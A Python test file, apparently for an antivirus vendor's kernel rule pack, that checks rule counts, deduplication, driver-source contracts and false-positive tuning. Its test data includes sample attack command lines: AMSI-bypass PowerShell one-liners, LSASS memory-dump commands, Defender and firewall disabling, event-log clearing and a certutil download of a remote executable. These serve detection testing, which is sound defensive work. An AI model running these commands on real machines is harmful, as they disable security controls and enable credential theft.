"""2027-01-02 内核主动防御规则包回归：容量、去重、新规则与误报收敛。

不启动驱动、不运行样本；只校验规则包数据契约与驱动源码契约的静态一致性。
"""
from __future__ import annotations

from collections import Counter
from pathlib import Path

from dreamav.guard import apiguard_rulepack as rp
from dreamav.r0 import api_guard_client as ag

ROOT = Path(__file__).resolve().parents[1]


def _rules():
    return list(rp.BUILTIN_SYSTEM_RULES)


def _signatures(rules):
    return Counter(
        (r["type"], r["action"], r.get("caller"), r.get("target"),
         r.get("value"), tuple(r.get("operations") or []), r.get("access_mask"))
        for r in rules
    )


def test_rulepack_budget_exact_and_ordered_without_duplicates() -> None:
    rules = _rules()
    assert len(rules) == 436
    assert Counter(r["action"] for r in rules) == {"block": 346, "monitor": 90}
    assert Counter((r["type"], r["action"]) for r in rules) == {
        ("process_access", "block"): 55, ("process_access", "monitor"): 1,
        ("registry", "block"): 60, ("registry", "monitor"): 33,
        ("process_create", "block"): 231, ("process_create", "monitor"): 24,
        ("kernel_image", "monitor"): 7, ("thread_create", "monitor"): 25,
    }
    assert not [sig for sig, count in _signatures(rules).items() if count > 1]
    for rule_type in ("process_access", "registry", "process_create",
                      "kernel_image", "thread_create"):
        actions = [r["action"] for r in rules if r["type"] == rule_type]
        if "block" in actions and "monitor" in actions:
            last_block = max(i for i, a in enumerate(actions) if a == "block")
            first_monitor = min(i for i, a in enumerate(actions) if a == "monitor")
            assert last_block < first_monitor, rule_type
    normalized = ag.normalize_rules(rules)
    assert len(normalized) == 436
    assert ag.MAX_RULES - len(normalized) == 76
    assert len(normalized) <= ag.MAX_OWNER_RULES == 480
    assert ag.MAX_RULES - ag.MAX_OWNER_RULES == 32
    # Every process_access mask is accepted by the driver's validation union.
    allowed = 0x1FFB | 0x07B3
    for rule in normalized:
        if rule["type"] == ag.RULE_PROCESS_ACCESS:
            assert rule["access_mask"] & ~allowed == 0, rule


def test_process_access_covers_firefox_and_font_host() -> None:
    rules = _rules()
    access = [r for r in rules if r["type"] == "process_access" and r["action"] == "block"]
    firefox = next(r for r in access if r["caller"] == "firefox.exe" and r["target"] == "*")
    assert firefox["access_mask"] == rp.INJECTION_WRITE_MASK
    font = next(r for r in access if r["caller"] == "*" and r["target"] == "fontdrvhost.exe")
    assert font["access_mask"] == rp.INJECTION_TARGET_MASK
    # Target mask still excludes VM_READ/TERMINATE so scanners and stop work.
    assert font["access_mask"] & 0x10 == 0 and font["access_mask"] & 0x1 == 0


def test_registry_hardening_rules_and_logon_persistence() -> None:
    rules = _rules()
    blocks = [r for r in rules if r["type"] == "registry" and r["action"] == "block"]
    by_key = {(r["target"].lower(), r["value"].lower()): r for r in blocks}

    ppl = by_key[(r"hklm\system\*controlset*\control\lsa", "runasppl*")]
    assert set(ppl["operations"]) == {"set_value", "delete_value"}
    verifier = by_key[
        (r"hklm\software\*microsoft\windows nt\currentversion\image file execution options\*",
         "verifierdlls")]
    assert verifier["operations"] == ["set_value"]
    winlogon_notify = by_key[
        (r"hklm\software\microsoft\windows nt\currentversion\winlogon\notify*", "")]
    assert winlogon_notify["operations"] == "all"
    logon_script = by_key[(r"hku\*\environment", "userinitmprlogonscript")]
    assert logon_script["operations"] == ["set_value"]
    known_dlls = by_key[
        (r"hklm\system\*controlset*\control\session manager\knowndlls", "")]
    assert set(known_dlls["operations"]) == {"set_value", "delete_value"}
    boot_execute = by_key[
        (r"hklm\system\*controlset*\control\session manager", "bootexecute")]
    assert set(boot_execute["operations"]) == {"set_value", "delete_value"}
    gina = by_key[
        (r"hklm\software\microsoft\windows nt\currentversion\winlogon", "ginadll")]
    assert set(gina["operations"]) == {"set_value", "delete_value"}
    vdb = by_key[
        (r"hklm\system\*controlset*\control\ci\config",
         "vulnerabledriverblocklistenable")]
    assert set(vdb["operations"]) == {"set_value", "delete_value"}

    monitors = {(r["target"].lower(), r["value"].lower()) for r in rules
                if r["type"] == "registry" and r["action"] == "monitor"}
    assert (r"hklm\software\microsoft\windows nt\currentversion\authentication\credential provider*", "") in monitors
    assert (r"hklm\software\*microsoft\windows nt\currentversion\windows*", "") in monitors
    assert (r"hklm\software\*microsoft\active setup\installed components*", "") in monitors
    assert (r"hklm\system\*controlset*\services\winsock2*", "") in monitors
    assert (r"hku\*\software\microsoft\windows nt\currentversion\windows", "") in monitors
    assert (r"hklm\system\*controlset*\control\networkprovider*", "") in monitors


def test_process_create_parent_child_chains_and_fp_tuning() -> None:
    rules = _rules()
    blocks = [(str(r["caller"]).lower(), str(r["target"]).lower(), str(r.get("value", "")).lower())
              for r in rules if r["type"] == "process_create" and r["action"] == "block"]
    block_set = set(blocks)
    for appidsvc in (
        ("net*.exe", "*stop*app*id*"),
        ("p*w*sh*.exe", "*stop-service*app*id*"),
    ):
        assert ("*", appidsvc[0], appidsvc[1]) in block_set
    for retired in (
        ("sc.exe", "*config*appidsvc*start*=*disabled*"),
        ("sc.exe", "*config*appidsvc*start*=*demand*"),
        ("p*w*sh*.exe", "*set-service*appidsvc*disabled*"),
        ("p*w*sh*.exe", "*set-service*disabled*appidsvc*"),
        ("p*w*sh*.exe", "*set-service*appidsvc*manual*"),
        ("p*w*sh*.exe", "*set-service*manual*appidsvc*"),
    ):
        assert ("*", retired[0], retired[1]) not in block_set
    assert next(
        r for r in rules
        if r["type"] == "registry" and r["action"] == "block"
        and r["target"].lower() == r"hklm\system\*controlset*\services\appidsvc"
        and r["value"] == "Start"
    )["operations"] == ["set_value", "delete_value"]
    for caller in ("msedge*.exe", "chrome.exe", "firefox.exe"):
        for target in ("cmd.exe", "p*w*sh*.exe", "mshta.exe", "*script.exe",
                       "rundll32.exe", "regsvr32.exe"):
            assert (caller, target, "*") in block_set, (caller, target)
        assert (caller, "p*w*sh*.exe", "* -enc*") not in block_set
    for caller in ("winword.exe", "excel.exe", "outlook.exe", "powerpnt.exe"):
        for target in ("rundll32.exe", "regsvr32.exe"):
            assert (caller, target, "*") in block_set, (caller, target)
    for caller in ("winword.exe", "excel.exe", "outlook.exe", "powerpnt.exe"):
        for target in ("cmd.exe", "p*w*sh*.exe"):
            assert (caller, target, "*") in block_set, (caller, target)
        assert (caller, "p*w*sh*.exe", "* -enc*") not in block_set
    for target in ("cmd.exe", "p*w*sh*.exe", "*script.exe", "mshta.exe",
                   "rundll32.exe", "regsvr32.exe"):
        assert ("wininit.exe", target, "*") in block_set, target
    assert ("*", "certutil.exe", r"*urlcache*\\*") in block_set
    assert ("*", "schtasks.exe", "*change*windows defender*") in block_set
    # Script hosts block remote URL forms via *://* (the driver's one-way
    # separator matching makes that cover http:// and https://) without
    # matching harmless WSH switches //nologo, //B or //E:jscript.
    assert ("*", "*script.exe", "*://*") in block_set
    assert ("*", "*script.exe", r"*\\*") not in block_set
    for caller in (r"*\users\*", r"*\temp\*"):
        assert (caller, "netsh.exe", "*interface*portproxy*add*") in block_set, caller
    # Broad /deletevalue caused false positives on developer bcdedit operations;
    # security-critical values keep dedicated rules instead.
    assert ("*", "bcdedit.exe", "* /deletevalue *") not in block_set
    assert ("*", "bcdedit.exe", "*deletevalue*recoveryenabled*") in block_set
    assert ("*", "bcdedit.exe", "*deletevalue*bootstatuspolicy*") in block_set
    assert ("*", "bcdedit.exe", "* /delete *") in block_set

    monitors = {(str(r["caller"]).lower(), str(r["target"]).lower(),
                 str(r.get("value", "")).lower())
                for r in rules if r["type"] == "process_create" and r["action"] == "monitor"}
    assert ("*", "schtasks.exe", "* /change*") in monitors
    assert ("*", "netsh.exe", "*interface*portproxy*") in monitors


def test_kernel_image_and_thread_monitor_merge() -> None:
    rules = _rules()
    images = {(r["target"].lower(), r["value"]) for r in rules if r["type"] == "kernel_image"}
    assert (r"*\appdata\*", "kernel") not in images
    assert (r"*\users\*", "kernel") in images
    assert len(images) == 7
    threads = {r["target"].lower() for r in rules if r["type"] == "thread_create"}
    for target in (r"*fontdrvhost.exe", r"*taskhostw.exe",
                   r"*runtimebroker.exe", r"*sihost.exe"):
        assert target in threads


def test_driver_source_contracts_match_new_semantics() -> None:
    driver_dir = ROOT / "driver" / "DreamAVApiGuard"
    intercept = (driver_dir / "Intercept.c").read_text(encoding="utf-8")
    driver = (driver_dir / "Driver.c").read_text(encoding="utf-8")
    proto = (driver_dir / "Protocol.h").read_text(encoding="utf-8")
    create_case = intercept.split("case RegNtPreCreateKeyEx:", 1)[1].split("break;", 1)[0]
    assert "keyObject = info->RootObject;" in create_case
    assert "rawKeyName = info->CompleteName;" in create_case
    mapping = driver.split("BOOLEAN ApigFindProcessRule(", 1)[1].split("ExReleasePushLockShared", 1)[0]
    assert "if (ThreadTarget && rule->AccessMask != 0)" in mapping
    assert "rule->AccessMask & DREAMAV_APIG_PROC_INJECTION_MASK" in mapping
    assert "effectiveMask |= DREAMAV_APIG_THREAD_SET_CONTEXT;" in mapping
    assert "rule->AccessMask & DREAMAV_APIG_PROC_DUP_HANDLE" in mapping
    assert "effectiveMask |= DREAMAV_APIG_THREAD_TOKEN_RIGHTS;" in mapping
    assert "#define DREAMAV_APIG_THREAD_SET_CONTEXT 0x00000010u" in proto
    assert "#define DREAMAV_APIG_PROC_DUP_HANDLE 0x00000040u" in proto
    assert "0x00000080u | 0x00000100u | 0x00000200u" in proto
    # Thread mapping math sanity check for all masks used by the rule pack.
    allowed = 0x07B3
    injection = 0x2 | 0x8 | 0x20 | 0x40
    token = 0x80 | 0x100 | 0x200
    for mask in (0x2A, 0x6A, 0x7A, 0x7B):
        effective = mask & allowed
        if mask & injection:
            effective |= 0x10
        if mask & 0x40:
            effective |= token
        assert effective & 0x10, hex(mask)
        if mask in (0x6A, 0x7A, 0x7B):
            assert effective & token, hex(mask)
        if mask == 0x2A:
            assert effective & token == 0
        assert effective & ~allowed == 0


def test_batch_114_uac_service_and_lsass_dump_rules() -> None:
    rules = _rules()
    reg_values = {(r["target"].lower(), r["value"].lower(), tuple(r["operations"]))
                  for r in rules if r["type"] == "registry" and r["action"] == "block"}
    assert (r"hklm\software\microsoft\windows\currentversion\policies\system",
            "localaccounttokenfilterpolicy", ("set_value",)) in reg_values
    for service in ("windefend", "wdnissvc", "sense", "mpssvc", "wscsvc", "appidsvc"):
        assert (fr"hklm\system\*controlset*\services\{service}",
                "start", ("set_value", "delete_value")) in reg_values

    pa_blocks = {(r["target"].lower(), r["caller"].lower(), r["access_mask"])
                 for r in rules if r["type"] == "process_access" and r["action"] == "block"}
    assert ("logonui.exe", "*", rp.PROCESS_STRIP_MASK) in pa_blocks
    assert ("consent.exe", "*", rp.PROCESS_STRIP_MASK) in pa_blocks

    pc_blocks = {(r["caller"].lower(), r["target"].lower(), r["value"].lower())
                 for r in rules if r["type"] == "process_create" and r["action"] == "block"}
    assert ("*", "sc.exe", "*stop*app*id*") in pc_blocks
    assert ("*", "p*w*sh*.exe", "*stop-service*app*id*") in pc_blocks
    assert ("*", "rundll32.exe", "*comsvcs*minidump*") in pc_blocks
    assert ("*", "rundll32.exe", "*comsvcs*#24*") in pc_blocks


def test_batch_116_eventlog_bfe_and_security_health_service_demotion_rules() -> None:
    rules = _rules()
    normalized = ag.normalize_rules(rules)
    pc_blocks = {(r["caller"].lower(), r["target"].lower(), r["value"].lower())
                 for r in rules if r["type"] == "process_create" and r["action"] == "block"}

    # Start-value registry blocks now cover SCM demotion (including
    # ControlSetNNN writes), so the command-line config/set-service rules were
    # deliberately retired to free 52 slots without losing enforcement.
    for service in ("eventlog", "bfe", "securityhealthservice"):
        pattern = fr"\registry\machine\system\*controlset*\services\{service}"
        assert any(
            str(r["target"]).lower() == pattern and r["value"].lower() == "start"
            for r in normalized if r["type"] == ag.RULE_REGISTRY
            and r["action"] == ag.ACTION_BLOCK
        ), service
        assert any(
            str(r["target"]).lower() == fr"hklm\system\*controlset*\services\{service}"
            and r["value"].lower() == "start"
            for r in rules if r["type"] == "registry" and r["action"] == "block"
        ), service
    # Stop-path command rules remain (registry Start blocks cannot stop a
    # running service); SecurityHealthService additionally gains Set-Service
    # -StartupType Stop coverage.
    for row in (
        ("p*w*sh*.exe", "*stop-service*security*service*"),
        ("p*w*sh*.exe", "*set-service*security*service*stop*"),
    ):
        assert ("*", row[0], row[1]) in pc_blocks, row
    for retired in (
        ("sc.exe", "*config*eventlog*start*=*demand*"),
        ("p*w*sh*.exe", "*set-service*eventlog*manual*"),
        ("p*w*sh*.exe", "*set-service*manual*eventlog*"),
        ("sc.exe", "*config*bfe*start*=*demand*"),
        ("p*w*sh*.exe", "*set-service*bfe*manual*"),
        ("p*w*sh*.exe", "*set-service*manual*bfe*"),
        ("p*w*sh*.exe", "*set-service*securityhealthservice*disabled*"),
        ("p*w*sh*.exe", "*set-service*disabled*securityhealthservice*"),
    ):
        assert ("*", retired[0], retired[1]) not in pc_blocks, retired
    # Normal queries and restoration to automatic start are not blocked.
    for row in (
        ("sc.exe", "*query*eventlog*"),
        ("sc.exe", "*config*eventlog*start*=*auto*"),
        ("sc.exe", "*config*bfe*start*=*auto*"),
        ("p*w*sh*.exe", "*get-service*securityhealthservice*"),
        ("p*w*sh*.exe", "*set-service*securityhealthservice*automatic*"),
    ):
        assert ("*", row[0], row[1]) not in pc_blocks


def test_batch_115_eventlog_bfe_and_security_health_service_rules() -> None:
    rules = _rules()
    reg_values = {(r["target"].lower(), r["value"].lower(), tuple(r["operations"]))
                  for r in rules if r["type"] == "registry" and r["action"] == "block"}
    for service in ("eventlog", "bfe", "securityhealthservice"):
        assert (fr"hklm\system\*controlset*\services\{service}",
                "start", ("set_value", "delete_value")) in reg_values

    pc_blocks = {(r["caller"].lower(), r["target"].lower(), r["value"].lower())
                 for r in rules if r["type"] == "process_create" and r["action"] == "block"}
    for row in (
        ("sc.exe", "*stop*event*log*"),
        ("net*.exe", "*stop*event*log*"),
        ("p*w*sh*.exe", "*stop-service*event*log*"),
        ("p*w*sh*.exe", "*set-service*event*log*stop*"),
        ("sc.exe", "*stop*bfe*"),
        ("net*.exe", "*stop*bfe*"),
        ("p*w*sh*.exe", "*stop-service*bfe*"),
        ("p*w*sh*.exe", "*set-service*bfe*stop*"),
    ):
        assert ("*", row[0], row[1]) in pc_blocks, row
    # Disabled/manual startup demotion is now enforced by the registry Start
    # rule instead of duplicated command-line rules.
    for row in (
        ("sc.exe", "*config*eventlog*start*=*disabled*"),
        ("p*w*sh*.exe", "*set-service*eventlog*disabled*"),
        ("p*w*sh*.exe", "*set-service*disabled*eventlog*"),
        ("sc.exe", "*config*bfe*start*=*disabled*"),
        ("p*w*sh*.exe", "*set-service*bfe*disabled*"),
        ("p*w*sh*.exe", "*set-service*disabled*bfe*"),
    ):
        assert ("*", row[0], row[1]) not in pc_blocks, row
    # Normal read/start/automatic recovery of these services is not blocked.
    assert ("*", "p*w*sh*.exe", "*get-service*eventlog*") not in pc_blocks
    assert ("*", "sc.exe", "*query*eventlog*") not in pc_blocks
    assert ("*", "sc.exe", "*start*eventlog*") not in pc_blocks
    assert ("*", "sc.exe", "*start*bfe*") not in pc_blocks
    assert ("*", "sc.exe", "*config*eventlog*start*=*auto*") not in pc_blocks
    assert ("*", "p*w*sh*.exe", "*set-service*eventlog*automatic*") not in pc_blocks


def test_batch_117_eventlog_clear_block_rules() -> None:
    rules = _rules()
    pc_blocks = {(r["caller"].lower(), r["target"].lower(), r["value"].lower())
                 for r in rules if r["type"] == "process_create" and r["action"] == "block"}
    for row in (
        ("wevtutil.exe", "* cl*security*"),
        ("wevtutil.exe", "* cl*system*"),
        ("wevtutil.exe", "* cl*application*"),
        ("p*w*sh*.exe", "*clear-eventlog*security*"),
        ("p*w*sh*.exe", "*clear-eventlog*system*"),
        ("p*w*sh*.exe", "*clear-eventlog*application*"),
    ):
        assert ("*", row[0], row[1]) in pc_blocks, row
    import fnmatch
    for allowed in (
        "wevtutil.evt epl Security C:\\clear\\security.evtx",
        "wevtutil.exe epl Security C:\\clear\\security.evtx",
        "wevtutil.exe qe Security /f:text",
        "wevtutil.exe qe System /f:text /q:*[System[(Level=1)]]",
        "wevtutil.exe gl Security",
    ):
        assert not any(fnmatch.fnmatchcase(allowed.lower(), row[1])
                       for row in pc_blocks if row[0] == "wevtutil.exe"), allowed
    # Queries, exports and non-critical log names are not in the new block set.
    for row in (
        ("wevtutil.exe", "* cl*"),
        ("p*w*sh*.exe", "*get-winevent*security*"),
    ):
        assert ("*", row[0], row[1]) not in pc_blocks, row
    # The broad wevtutil monitor remains available for non-critical logs.
    pc_monitors = {(r["caller"].lower(), r["target"].lower(), r["value"].lower())
                   for r in rules if r["type"] == "process_create" and r["action"] == "monitor"}
    assert ("*", "wevtutil.exe", "* cl*") in pc_monitors
def test_batch_118_firewall_block_and_service_acl_tamper_rules() -> None:
    import fnmatch

    rules = _rules()
    pc_blocks = {(r["caller"].lower(), r["target"].lower(), r["value"].lower())
                 for r in rules if r["type"] == "process_create" and r["action"] == "block"}
    pc_monitors = {(r["caller"].lower(), r["target"].lower(), r["value"].lower())
                   for r in rules if r["type"] == "process_create" and r["action"] == "monitor"}
    for row in (
        ("*", "netsh.exe", "*advfirewall*state*off*"),
        ("*", "netsh.exe", "*advfirewall*reset*"),
        ("*", "netsh.exe", "*firewall*opmode*disable*"),
    ):
        assert row in pc_blocks, row
        assert row not in pc_monitors, row
    for service in ("windefend", "wscsvc", "mpssvc", "securityhealthservice", "eventlog", "bfe"):
        assert ("*", "sc.exe", f"*sdset*{service}*") in pc_blocks
    # Normal firewall queries/disable-rule management and service ACL reads stay allowed.
    assert not any(
        fnmatch.fnmatchcase(cmd.lower(), pattern)
        for _, target, pattern in pc_blocks
        if target == "netsh.exe"
        for cmd in ("netsh advfirewall show allprofiles state",
                    "netsh advfirewall set allprofiles state on",
                    "netsh advfirewall firewall add rule name=web dir=in action=allow protocol=TCP localport=80")
    )
    assert not any(
        fnmatch.fnmatchcase(cmd.lower(), pattern)
        for _, target, pattern in pc_blocks
        if target == "sc.exe"
        for cmd in ("sc query windefend", "sc qc windefend", "sc sdshow windefend",
                    "sc config windefend start= auto")
    )

def test_batch_119_rule_fusion_and_gap_closure() -> None:
    import fnmatch

    rules = _rules()
    pc_blocks = {(r["caller"].lower(), r["target"].lower(), r["value"].lower())
                 for r in rules if r["type"] == "process_create" and r["action"] == "block"}

    # Fused compact rules that replaced more granular duplicates.
    for row in (
        ("p*w*sh*.exe", "*amsiutils*"),
        ("p*w*sh*.exe", "*amsi*virtualprotect*"),
        ("p*w*sh*.exe", "*amsi*writeprocessmemory*"),
        ("p*w*sh*.exe", "*amsi*bypass*"),
        ("*minidump*.exe", "*lsass*"),
        ("p*w*sh*.exe", "*set-mppreference*-disable*true*"),
        ("net*.exe", "*stop*app*id*"),
    ):
        assert ("*", row[0], row[1]) in pc_blocks, row
    for removed in (
        ("p*w*sh*.exe", "*amsiutils*getfield*"),
        ("p*w*sh*.exe", "*amsiutils*setvalue*"),
        ("p*w*sh*.exe", "*amsiscanbuffer*virtualprotect*"),
        ("p*w*sh*.exe", "*amsi.dll*virtualprotect*"),
        ("p*w*sh*.exe", "*amsi bypass*"),
        ("p*w*sh*.exe", "*amsi-bypass*"),
        ("p*w*sh*.exe", "*amsi_bypass*"),
        ("*minidumper*.exe", "*lsass*"),
        ("*minidump64*.exe", "*lsass*"),
        ("*rundll32*.exe", "*comsvcs*lsass*"),
        ("p*w*sh*.exe", "*set-mppreference*-disable*$true*"),
        ("p*w*sh*.exe", "*set-mppreference*-disable* true*"),
        ("taskkill.exe", "*sense*.exe*"),
        ("taskkill.exe", "*nissrv.exe*"),
        ("net.exe", "*stop*app*id*"),
        ("net1.exe", "*stop*app*id*"),
    ):
        assert ("*", removed[0], removed[1]) not in pc_blocks, removed

    # AppIDSvc / SecurityHealthService startup demotion is enforced at the
    # registry Start layer (real ControlSetNNN paths included); the former
    # command-line rules were retired in the 1.23 fusion pass.
    reg_blocks = [
        r for r in rules if r["type"] == "registry" and r["action"] == "block"
        and str(r.get("value", "")).lower() == "start"
    ]
    for service in ("appidsvc", "securityhealthservice"):
        rows = [r for r in reg_blocks
                if r["target"].lower() == fr"hklm\system\*controlset*\services\{service}"]
        assert rows and tuple(rows[0]["operations"]) == ("set_value", "delete_value")
    for retired in (
        ("sc.exe", "*config*appidsvc*start*=*demand*"),
        ("p*w*sh*.exe", "*set-service*appidsvc*manual*"),
        ("p*w*sh*.exe", "*set-service*manual*appidsvc*"),
        ("p*w*sh*.exe", "*set-service*securityhealthservice*manual*"),
        ("p*w*sh*.exe", "*set-service*manual*securityhealthservice*"),
    ):
        assert ("*", retired[0], retired[1]) not in pc_blocks, retired
    assert ("*", "net*.exe", "*stop*security*service*") in pc_blocks

    def matches(command: str, target: str) -> bool:
        cmd = command.lower()
        return any(fnmatch.fnmatchcase(cmd, pat) and fnmatch.fnmatchcase(
            "powershell.exe" if target == "p*w*sh*.exe" else target.lower(), tgt)
            for caller, tgt, pat in pc_blocks if caller == "*" and tgt == target)

    # Fused AMSI patterns still catch all prior spellings and bypass variants.
    for cmd in (
        r"powershell -c $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils');$a.GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)",
        r"powershell -c $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils');$a.GetField('amsiContext','NonPublic,Static').SetValue($null,[IntPtr]::Zero)",
        r"powershell -c $p=[Runtime.InteropServices.Marshal]::GetProcAddress($m,'AmsiScanBuffer'); VirtualProtect($p,0x1000,0x40,[ref]$old)",
        r"powershell -c $p=[Runtime.InteropServices.Marshal]::GetProcAddress($m,'AmsiScanBuffer'); WriteProcessMemory($h,$p,$b,$l,[ref]$w)",
        r"powershell -c [DllImport('amsi.dll')] ... VirtualProtect",
        "powershell -File amsi-bypass.ps1",
        "powershell -c amsi_bypass",
        "powershell -c amsi bypass",
    ):
        assert matches(cmd, "p*w*sh*.exe"), cmd
    for cmd in (
        "powershell -NoProfile -Command Get-Process",
        r"powershell -c echo AmsiScanBuffer documentation",
        r"powershell -ExecutionPolicy Bypass -File C:\Tools\amsi_audit.ps1",
    ):
        assert not matches(cmd, "p*w*sh*.exe"), cmd

    # Fused Defender disable / taskkill / LSASS dump / wevtutil clear patterns.
    for cmd in (
        "powershell -Command Set-MpPreference -DisableRealtimeMonitoring $true",
        "powershell -Command Set-MpPreference -DisableRealtimeMonitoring true",
        'powershell -Command Set-MpPreference -DisableRealtimeMonitoring "true"',
    ):
        assert matches(cmd, "p*w*sh*.exe"), cmd
    for cmd in (
        "powershell -Command Set-MpPreference -DisableRealtimeMonitoring $false",
        "powershell -Command Set-MpPreference -DisableRealtimeMonitoring 0",
        "powershell -Command Set-MpPreference -DisableRealtimeMonitoring False",
    ):
        assert not matches(cmd, "p*w*sh*.exe"), cmd
    # taskkill rules for Sense/NisSrv were redundant with kernel process_access
    # 0x7B blocks (PROCESS_TERMINATE stripped for every caller) and are gone;
    # command lines must not be double-covered here.
    assert not matches("taskkill /f /im MsSense.exe", "taskkill.exe")
    assert not matches("taskkill /f /im SenseIR.exe", "taskkill.exe")
    assert not matches("taskkill /f /im notepad.exe", "taskkill.exe")
    for cmd in (
        "minidumper.exe -n -t 0x2 lsass_gitmd 1468",
        "minidump64.exe 700 lsass.dmp",
    ):
        assert matches(cmd, "*minidump*.exe"), cmd
    for cmd in ("wevtutil cl Security", "wevtutil clear-log Security",
                "wevtutil.exe clear-log Application"):
        assert matches(cmd, "wevtutil.exe"), cmd
    for cmd in ("wevtutil.exe epl Security C:\\clear\\security.evtx",
                "wevtutil.exe qe System /f:text",
                "wevtutil.exe gl Security"):
        assert not matches(cmd, "wevtutil.exe"), cmd
    # Demotion commands are no longer matched at process_create; the registry
    # Start block catches the resulting ControlSetNNN write.  Automatic start
    # remains allowed at both layers.
    for cmd in (
        "sc config AppIDSvc start= demand",
        "powershell Set-Service -Name AppIDSvc -StartupType Manual",
        "powershell Set-Service -StartupType Manual -Name SecurityHealthService",
        "powershell Set-Service -Name SecurityHealthService -StartupType Manual",
    ):
        target = "sc.exe" if cmd.startswith("sc ") else "p*w*sh*.exe"
        assert not matches(cmd, target), cmd
    normalized = ag.normalize_rules(rules)
    for service in ("appidsvc", "securityhealthservice"):
        arg = (r"hklm\system\*controlset*\services" + "\\" + service).lower()
        pattern = next(
            str(r["target"]).lower() for r in normalized
            if r["type"] == ag.RULE_REGISTRY and r["action"] == ag.ACTION_BLOCK
            and str(r.get("value", "")).lower() == "start"
            and str(r["target"]).lower().endswith("\\services\\" + service)
        )
        assert arg.endswith("\\" + service)
        for cs in ("ControlSet001", "ControlSet002", "CurrentControlSet"):
            assert fnmatch.fnmatchcase(
                fr"\Registry\Machine\SYSTEM\{cs}\Services\{service}".lower(), pattern)
    for cmd in ("sc config AppIDSvc start= auto",
                "powershell Set-Service -Name AppIDSvc -StartupType Automatic",
                "powershell Set-Service -Name SecurityHealthService -StartupType Automatic",
                "sc query AppIDSvc"):
        target = "sc.exe" if cmd.startswith("sc ") else "p*w*sh*.exe"
        assert not matches(cmd, target), cmd
    assert matches("net stop SecurityHealthService", "net*.exe")
    assert not matches("net start SecurityHealthService", "net*.exe")
def test_batch_120_rule_dedup_and_high_confidence_blocks() -> None:
    import fnmatch

    rules = _rules()
    assert len(rules) == 436
    assert sum(1 for r in rules if r["action"] == "block") == 346
    assert ag.MAX_RULES - len(ag.normalize_rules(rules)) == 76
    assert not any(r["target"] == "sc.exe" and "trustedinstaller" in str(r.get("value", "")).lower()
                   for r in rules)
    assert next(
        r for r in rules
        if r["type"] == "registry" and r["action"] == "block"
        and r["target"].lower().endswith(r"\services\trustedinstaller")
        and r["operations"] == ["delete_key"]
    )

    # Three INJECTION_TARGET_MASK (0x6A) rules duplicated full-mask (0x7B)
    # core block rules for the same caller/target.  The 0x7B rule is a strict
    # superset mask and remains, so detection coverage is unchanged.
    pa_blocks = [r for r in rules if r["type"] == "process_access" and r["action"] == "block"]
    for target in ("logonui.exe", "consent.exe", "*sense*.exe"):
        rows = [r for r in pa_blocks if r["caller"] == "*" and r["target"].lower() == target]
        assert [r["access_mask"] for r in rows] == [rp.PROCESS_STRIP_MASK], target
        assert rows[0]["access_mask"] & rp.INJECTION_TARGET_MASK == rp.INJECTION_TARGET_MASK
    for target in ("spp*.exe", "search*.exe"):
        rows = [r for r in pa_blocks if r["caller"] == "*" and r["target"].lower() == target]
        assert [r["access_mask"] for r in rows] == [rp.INJECTION_TARGET_MASK], target

    pc_blocks = {(r["caller"].lower(), r["target"].lower(), r["value"].lower())
                 for r in rules if r["type"] == "process_create" and r["action"] == "block"}
    for row in (
        ("auditpol.exe", "* /set*disable*"),
        ("fsutil.exe", "*usn*deletejournal*"),
        ("wmic.exe", "*process*call*create*cmd*"),
        ("wmic.exe", "*process*call*create*certutil*"),
        ("wevtutil.exe", "* /e:false*"),
    ):
        assert ("*", row[0], row[1]) in pc_blocks, row
    # fsutil deletejournal was upgraded from monitor to block; no duplicate monitor remains.
    pc_monitors = {(r["caller"].lower(), r["target"].lower(), r["value"].lower())
                   for r in rules if r["type"] == "process_create" and r["action"] == "monitor"}
    assert ("*", "fsutil.exe", "*usn*deletejournal*") not in pc_monitors

    def matches(command: str, target: str) -> bool:
        cmd = command.lower()
        return any(fnmatch.fnmatchcase(cmd, pat) and fnmatch.fnmatchcase(target.lower(), tgt)
                   for caller, tgt, pat in pc_blocks if caller == "*")

    for cmd, target in (
        (r"auditpol /set /category:* /success:disable", "auditpol.exe"),
        (r"auditpol.exe /set /subcategory:Logon /failure:disable", "auditpol.exe"),
        (r"fsutil usn deletejournal /d C:", "fsutil.exe"),
        (r"wmic process call create cmd.exe /c whoami", "wmic.exe"),
        (r"wmic process call create certutil -urlcache -f http://x/a.exe", "wmic.exe"),
        (r"wevtutil sl Security /e:false", "wevtutil.exe"),
    ):
        assert matches(cmd, target), cmd
    for cmd, target in (
        (r"auditpol /get /category:*", "auditpol.exe"),
        (r"fsutil usn queryjournal C:", "fsutil.exe"),
        (r"wmic process get name", "wmic.exe"),
        (r"wmic process call create notepad.exe", None),
        (r"sc query TrustedInstaller", "sc.exe"),
        (r"wevtutil sl Security /e:true", "wevtutil.exe"),
        (r"wevtutil qe Security /f:text", "wevtutil.exe"),
    ):
        if target is None:
            continue
        assert not matches(cmd, target), cmd
    # Generic wmic process call create monitor still covers benign/other targets.
    assert ("*", "wmic.exe", "*process*call*create*") in pc_monitors
    assert matches("wmic process call create calc.exe", "wmic.exe") is False


def test_batch_121_rule_polish_detection_upgrade_and_noise_guards() -> None:
    import fnmatch

    rules = _rules()
    assert len(rules) == 436
    assert sum(1 for r in rules if r["action"] == "block") == 346
    assert ag.MAX_RULES - len(ag.normalize_rules(rules)) == 76

    # 1) WMIC -> PowerShell block broadened from encoded-only to any PowerShell
    # launch, without duplicating the old narrower rule.
    pc_blocks = {
        (r["caller"].lower(), r["target"].lower(), r["value"].lower())
        for r in rules if r["type"] == "process_create" and r["action"] == "block"
    }
    assert ("*", "wmic.exe", "*process*call*create*p*w*sh*") in pc_blocks
    assert not any(
        caller == "*" and target == "wmic.exe"
        and value == "*process*call*create*p*w*sh* -enc*"
        for caller, target, value in pc_blocks
    )

    def pc_match(command: str, target: str) -> bool:
        cmd = command.lower()
        return any(
            fnmatch.fnmatchcase(cmd, pat) and fnmatch.fnmatchcase(target.lower(), tgt)
            for caller, tgt, pat in pc_blocks if caller == "*"
        )

    for command in (
        'wmic process call create "powershell.exe -NoProfile -Command Get-Process"',
        "wmic process call create pwsh -NoLogo",
        'wmic process call create "powershell -enc SQBFAF"',
    ):
        assert pc_match(command, "wmic.exe"), command
    for benign in (
        "wmic process get name",
        "wmic process call create notepad.exe",
        "wmic os get caption",
    ):
        assert not pc_match(benign, "wmic.exe"), benign

    # 2) NisSrv.exe narrow 0x6A rule fused into full-mask *NisSrv.exe core block;
